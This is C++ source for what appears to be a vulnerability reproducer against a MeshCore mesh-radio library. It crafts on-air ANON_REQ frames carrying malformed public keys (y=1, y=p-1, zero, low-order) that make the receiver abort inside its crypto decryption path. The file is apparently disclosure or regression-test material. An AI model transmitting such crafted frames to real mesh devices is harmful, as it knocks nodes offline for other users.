// SPDX-License-Identifier: BSD-3-Clause
// R01: ANON_REQ from the air with a crafted sender_pubkey makes the
// receiver abort() inside the crypto backend.
//
// Usage: ./r01 <case>    case = y1 | y1sign | yminus1 | y0 | ok
// Each case builds a full on-air ANON_REQ frame (header 0x1D, flood,
// no path) addressed to bob, then runs the documented receive path:
//   decode_frame -> anon_enc_decrypt(bob_seed, frame.payload, ...)
#define MESHY_MESHCORE_IMPLEMENTATION
#include <meshy/meshcore/meshcore.h>
#include <cstdio>
#include <cstring>
#include <string>

using namespace meshy::meshcore;

int main(int argc, char** argv) {
    std::string which = argc > 1 ? argv[1] : "y1";
    std::uint8_t bob_seed[32]; std::memset(bob_seed, 0xBB, 32);
    std::uint8_t pk[32] = {};
    if (which == "y1")      { pk[0] = 0x01; }                       // y = 1  -> 1-y = 0, no inverse
    if (which == "y1sign")  { pk[0] = 0x01; pk[31] = 0x80; }        // same y, sign bit set
    if (which == "yminus1") { std::memset(pk, 0xFF, 32); pk[0] = 0xEC; pk[31] = 0x7F; } // y = p-1 -> u = 0
    if (which == "y0")      { /* all zero: y = 0 -> u = 1 (low order) */ }
    if (which == "ok")      { std::uint8_t s[32]; std::memset(s, 0xCC, 32); pubkey_from_seed(s, pk); }

    // Frame: header(route=Flood(1), type=AnonReq(7)) | plb=0 | dest(1) | pk(32) | mac(2) | ct(16)
    std::uint8_t frame[2 + 35 + 16] = {};
    frame[0] = pack_header(1, 0x07);
    frame[1] = 0x00;
    frame[2] = 0x7d;                        // bob's hash byte
    std::memcpy(frame + 3, pk, 32);
    frame[35] = 0x12; frame[36] = 0x34;     // arbitrary MAC
    for (int i = 0; i < 16; ++i) frame[37 + i] = static_cast<std::uint8_t>(i);

    Frame f;
    Status s = decode_frame(const_byte_span{frame, sizeof frame}, f);
    std::printf("decode_frame: %s, payload %zu bytes\n", to_string(s), f.payload.size);
    std::uint8_t pt[64];
    std::printf("calling anon_enc_decrypt (case %s)...\n", which.c_str());
    std::fflush(stdout);
    s = anon_enc_decrypt(bob_seed, f.payload, byte_span{pt, sizeof pt});
    std::printf("anon_enc_decrypt returned %s (process survived)\n", to_string(s));
    return 0;
}
